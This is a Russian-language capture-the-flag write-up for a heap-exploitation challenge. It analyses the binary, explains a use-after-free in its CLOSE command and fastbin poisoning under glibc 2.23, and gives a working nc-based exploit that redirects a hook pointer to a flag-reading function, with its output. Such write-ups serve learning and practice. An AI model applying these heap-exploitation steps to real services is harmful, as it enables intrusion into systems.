# Gateway

`#pwn` `#linux`

**Флаг:** `DataCity{g4t3w4y_l4t3_wr1t3_f4stb1n}`

## Анализ бинарника

Нужно достать некоторый действующий билет шлюза. Изучим команды:

![Gateway · иллюстрация 1](assets/01.webp)

По описанию программа:

- выделяет в куче блоки памяти по 96 байт под каждый запрос
- Одновременно всего 8 сессий
- `completion hook: installed` = в памяти (вероятно, тоже в куче) хранится структура или указатель на функцию (коллбэк/хук), которая вызывается при завершении работы
- Пакеты после `CLOSE` не отбрасываются - тут намек на `UAF`.

```bash
$ checksec gateway      [*] Checking for new versions of pwntools
    To disable this functionality, set the contents of /home/kali/.cache/.pwntools-cache-3.13/update to 'never' (old way).
    Or add the following lines to ~/.pwn.conf or /home/kali/.config/pwn.conf (or /etc/pwn.conf system-wide):
        [update]
        interval=never
[*] A newer version of pwntools is available on pypi (4.15.0 --> 4.15.1).
    Update with: $ pip install -U pwntools
[*] '/home/kali/Desktop/CTF/Gateway/player/gateway'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Стек неисполняемый и GOT доступна для записи. Строки (явно ловушечные)):

```text
┌──(kali㉿ kali)-[~/Desktop/CTF/Gateway/player]
└─$ strings gateway| grep 'DataCity'            cached ticket: DataCity{h00k_w4s_just_th3_d3f4ult}
FINAL ANSWER: DataCity{just_p01s0n_tc4ch3_fd}
```

## Узнаем версию glibc

```text
┌──(kali㉿ kali)-[~/Desktop/CTF/Gateway/player]
└─$ strings libc.so.6 | grep "GNU C Library"

GNU C Library (Ubuntu GLIBC 2.23-0ubuntu11.3) stable release version 2.23, by Roland McGrath et al.
```

В `glibc` 2.23 еще нет `tcache` (он появился в 2.26), поэтому все мелкие чанки сразу попадают в `fastbins`. Также хуки `__malloc_hook` и `__free_hook` еще не удалены (их убрали в 2.34) и доступны для записи. Возможные атаки:

- **Fastbin Dup (Double Free):** В `fastbin` проверяется только самый верхний чанк (`head`) на совпадение с освобождаемым. Если освободить чанк A, затем чанк B, а потом снова чанк A (`free(A) -> free(B) -> free(A)`), проверка обойдется, и в списке образуется цикл.
- **Fastbin Dup into Stack / Arbitrary Write:** Создав цикл в `fastbin`, можно перезаписать указатель `fd` освобожденного чанка, чтобы заставить `malloc` вернуть указатель на произвольную область памяти. Единственное требование - в целевой области должен находиться валидный байт размера (например, `0x7f` перед `__malloc_hook`).

### Функции и методы:

![Gateway · иллюстрация 2](assets/02.webp)

![Gateway · иллюстрация 3](assets/03.webp)

### Изучим `main`:

```c
undefined8 main(void)

{
  int iVar1;
  int local_cc;
  char local_c8 [128];
  Gateway local_48 [64];

  setvbuf(stdin,(char *)0x0,2,0);
  setvbuf(stdout,(char *)0x0,2,0);
  banner();
  Gateway::Gateway(local_48);
  while( true ) {
    while( true ) {
      printf("gatewayd> ");
      read_line(local_c8,0x80);
      iVar1 = strncmp(local_c8,"HELP",4);
      if (iVar1 != 0) break;
      help();
    }
    iVar1 = strncmp(local_c8,"QUIT",4);
    if (iVar1 == 0) break;
    iVar1 = strncmp(local_c8,"HOOK",4);
    if (iVar1 == 0) {
      Gateway::hook();
    }
    else {
      local_cc = -1;
      iVar1 = sscanf(local_c8,"OPEN %d",&local_cc);
      if (iVar1 == 1) {
        Gateway::open_session(local_48,local_cc);
      }
      else {
        iVar1 = sscanf(local_c8,"CLOSE %d",&local_cc);
        if (iVar1 == 1) {
          Gateway::close_session(local_48,local_cc);
        }
        else {
          iVar1 = sscanf(local_c8,"WRITE %d",&local_cc);
          if (iVar1 == 1) {
            Gateway::write_body(local_48,local_cc);
          }
          else {
            puts("500 unknown command");
          }
        }
      }
    }
  }
  puts("200 bye");
  return 0;
}
```

1. **Инициализация окружения и объектов**: `setvbuf(...)` - отключает буферизацию стандартного ввода и вывода `banner()` - выводит приветственное сообщение. `Gateway::Gateway(local_48)` - вызывает конструктор класса `Gateway`, инициализируя его структуру в стеке (`local_48` размером 64 байта). Вероятно, здесь же устанавливается указатель на функцию `completion hook`.
2. **Бесконечный цикл обработки команд**: Программа выводит приглашение `gatewayd>` и считывает до 128 байт (`0x80`) пользовательского ввода в буфер `local_c8` через `read_line`. Далее строка последовательно проверяется на совпадение с известными командами:
   - `HELP` - вызывает функцию `help()` (вывод справки).
   - `QUIT` - прерывает основной цикл, выводит `"200 bye"` и завершает программу.
   - `HOOK` - вызывает статический или глобальный метод `Gateway::hook()`, который запускает установленный хук завершения (именно сюда нужно подставить адрес функции `drain` для чтения флага).
     - парсит целое число с помощью `sscanf` и вызывает `Gateway::open_session(local_48, local_cc)` для выделения блока памяти (слаба).
     - вызывает `Gateway::close_session(local_48, local_cc)` для освобождения блока памяти.
     - вызывает `Gateway::write_body(local_48, local_cc)` для записи 96 байт данных в указанный слот. Если ни одна команда не подошла, выводится `"500 unknown command"`

### Изучим `drain`:

```c
void drain(void)

{
  size_t __n;
  ssize_t sVar1;
  undefined1 local_118 [256];
  char *local_18;
  int local_10;
  int local_c;

  local_c = open("/flag",0);
  if (local_c < 0) {
    local_18 = "gatewayd: flag store unavailable\n";
    __n = strlen("gatewayd: flag store unavailable\n");
    write(1,local_18,__n);
  }
  else {
    sVar1 = read(local_c,local_118,0xff);
    local_10 = (int)sVar1;
    if (0 < local_10) {
      write(1,local_118,(long)local_10);
    }
    close(local_c);
  }
  return;
}
```

Функция `drain` - целевая `win`-функция, которая **открывает, читает и выводит содержимое файла** `/flag` **в стандартный вывод (консоль)**.

1. **Открытие файла:** `local_c = open("/flag", 0);` Открывает файл `/flag` в режиме только для чтения (`0` соответствует `O_RDONLY`). Дескриптор файла сохраняется в `local_c`.
2. **Проверка на ошибку:** `if (local_c < 0)` Если файл не найден или нет прав доступа, программа выводит в `stdout` (дескриптор `1`) сообщение `"gatewayd: flag store unavailable\n"`.
3. **Чтение и вывод флага:** `sVar1 = read(local_c, local_118, 0xff);` - считывает до 255 байт (`0xff`) из файла в локальный буфер `local_118` на стеке. `write(1, local_118, (long)local_10);` - если прочитано больше 0 байт, печатает содержимое буфера в консоль. `close(local_c);` - закрывает файл.

Для решения нужно прыгнуть в `drain()` функцию. Она читает билет из файла `/flag`. Будем делать запись в освобожденный блок и подмену указателя Еще раз подключимся к стенду:

```text
gatewayd 1.4.0  DataCorp edge cache
request slabs: 96 bytes   sessions: 8   completion hook: installed
late packets after CLOSE are not discarded
gatewayd>
```

`96 bytes` - длина тела запроса, в шестнадцатеричном виде `0x60`. Сессий восемь, номера от `0` до `7`. Строка про поздние пакеты говорит, что данные после закрытия сессии не выбрасываются. То же самое потом видно в коде `close_session`.

- `OPEN` занимает буфер

![Gateway · иллюстрация 4](assets/04.webp)

- `CLOSE` освобождает его

![Gateway · иллюстрация 5](assets/05.webp)

- `WRITE` после ответа ждет ровно 96 байт и не ищет перевод строки

![Gateway · иллюстрация 6](assets/06.webp)

- `HOOK` вызывает обработчик завершения

![Gateway · иллюстрация 7](assets/07.webp)

- `QUIT` закрывает соединение

![Gateway · иллюстрация 8](assets/08.webp)

Вводим `HOOK` до любых других команд.

```text
gatewayd 1.4.0  DataCorp edge cache
request slabs: 96 bytes   sessions: 8   completion hook: installed
late packets after CLOSE are not discarded
gatewayd> HOOK
200 HOOK
gatewayd: completion hook (default)
cached ticket: DataCity{h00k_w4s_just_th3_d3f4ult}
gatewayd>
```

Это заводской обработчик `decoy` который выводит декойный флаг. Отдельные проверки того же протокола на стенде:

- `WRITE 0` без `OPEN` отвечает `404 no session`. `CLOSE 3` без сессии тоже.
- `OPEN 8` и `OPEN -1` отвечают `400 bad session`.
- После `OPEN 0` и `CLOSE 0` повторный `OPEN 0` отвечает `409 session busy` и новый буфер на этот номер не создается.
- Второй `CLOSE 0` подряд соединение обрывает. Второй строки `200 CLOSE` нет. Текст библиотеки в сокет не приходит. `HOOK` вызывает функцию, адрес которой лежит в объекте `gate`. Сейчас там `decoy`, поэтому печатается кэшированный билет. Нужно записать туда адрес `drain` (`0x4009f1`): эта функция читает `/flag`.

![Gateway · иллюстрация 9](assets/09.webp)

![Gateway · иллюстрация 10](assets/10.webp)

![Gateway · иллюстрация 11](assets/11.webp)

`CLOSE 0` отдаёт блок аллокатору, но в таблице сессий 0 не пишет. Слот 0 хранит старый адрес, поэтому `OPEN 0` отвечает `409`, а `WRITE 0` всё ещё пишет 96 байт в уже свободный блок. Аллокатор держит этот блок в списке свободных блоков размера `0x70`. Первые 8 байт такого блока - адрес следующего свободного блока, поле `fd`.

`CLOSE 0` оставляет блок в fastbin, а слот 0 хранит его адрес. `WRITE 0` пишет в первые 8 байт этого блока адрес `0x6020b0` - начало `gate`. У `gate` по смещению 8 уже лежит `0x71`, поэтому аллокатор принимает его за свободный блок той же корзины `0x70`.

Дальше 2 `OPEN` снимают список по одному звену:

- `OPEN 1` возвращает настоящий старый буфер.
- `OPEN 2` возвращает `gate+0x10`, само поле, которое вызывает `HOOK`. `OPEN` затирает там `decoy`.
- `WRITE 2` кладёт на это место `0x4009f1`.
- `HOOK` вызывает `drain`, и в сокет уходит содержимое `/flag`.

Будем делать **use-after-free в fastbin**: после `CLOSE` блок уже свободный, а `WRITE` по старому слоту всё ещё в него пишет:

```bash
python3 -c 'import sys; sys.stdout.buffer.write((0x6020b0).to_bytes(8, "little") + b"\x00"*88)' > body-gate.bin
python3 -c 'import sys; sys.stdout.buffer.write((0x4009f1).to_bytes(8, "little") + b"\x00"*88)' > body-drain.bin

{
  printf 'OPEN 0\nCLOSE 0\nWRITE 0\n'
  cat body-gate.bin
  printf 'OPEN 1\nOPEN 2\nWRITE 2\n'
  cat body-drain.bin
  printf 'HOOK\nQUIT\n'
} | nc 192.168.96.129 5001
```

1. `OPEN 0` берёт обычный буфер на 96 байт.
2. `CLOSE 0` кладёт его в список свободных. Слот 0 продолжает на него указывать.
3. `WRITE 0` и `body-gate.bin` записывают в `fd` адрес `0x6020b0`. Это начало объекта `gate`. Список теперь такой: старый буфер → `gate`.
4. `OPEN 1` забирает настоящий старый буфер. Хедером списка становится `0x6020b0`.
5. `OPEN 2` забирает `gate`. У него по смещению 8 лежит `0x71`: размер `0x70` и флаг `PREV_INUSE`, та же корзина, что у `malloc(0x60)`. Наружу выдаётся адрес пейлоада, `gate+0x10` = `0x6020c0`. Это как раз поле, которое вызывает `HOOK`. `OPEN` сразу затирает там 96 байт, и заводской `decoy` (`0x4009d6`) исчезает. Слот 2 сохраняет `0x6020c0`.
6. `WRITE 2` и `body-drain.bin` кладут на это место `0x4009f1`, адрес `drain`. Байт размера по смещению `0x78` запись не трогает.
7. `HOOK` читает 8 байт по `0x6020c0` и вызывает их. Там уже `drain`, он пишет в сокет содержимое `/flag`.

> **UAF**
>
> Каждый слот хранит адрес буфера сессии. Пока слот пуст, шлюз отклоняет `WRITE`. Команда `OPEN` выделяет буфер, а `CLOSE` освобождает его.
>
> ```text
> gatewayd> WRITE 0
> 404 no session
> gatewayd> OPEN 0
> 200 OPEN 0
> gatewayd> CLOSE 0
> 200 CLOSE 0
> ```
>
> Ошибка в `CLOSE`: после освобождения буфера в слоте остаётся его старый адрес. Для `WRITE` слот по-прежнему выглядит занятым, поэтому команда может записать данные в память, которая уже освобождена и может использоваться снова.

```bash
$ python3 -c 'import sys; sys.stdout.buffer.write((0x6020b0).to_bytes(8, "little") + b"\x00"*88)' > body-gate.bin
python3 -c 'import sys; sys.stdout.buffer.write((0x4009f1).to_bytes(8, "little") + b"\x00"*88)' > body-drain.bin

{
  printf 'OPEN 0\nCLOSE 0\nWRITE 0\n'
  cat body-gate.bin
  printf 'OPEN 1\nOPEN 2\nWRITE 2\n'
  cat body-drain.bin
  printf 'HOOK\nQUIT\n'
} | nc 127.0.0.1 5001     gatewayd 1.4.0  DataCorp edge cache
request slabs: 96 bytes   sessions: 8   completion hook: installed
late packets after CLOSE are not discarded
gatewayd> 200 OPEN 0
gatewayd> 200 CLOSE 0
gatewayd> 300 WRITE 0 96
200 WROTE 0
gatewayd> 200 OPEN 1
gatewayd> 200 OPEN 2
gatewayd> 300 WRITE 2 96
200 WROTE 2
gatewayd> 200 HOOK
DataCity{g4t3w4y_l4t3_wr1t3_f4stb1n}
gatewayd> 200 bye
```
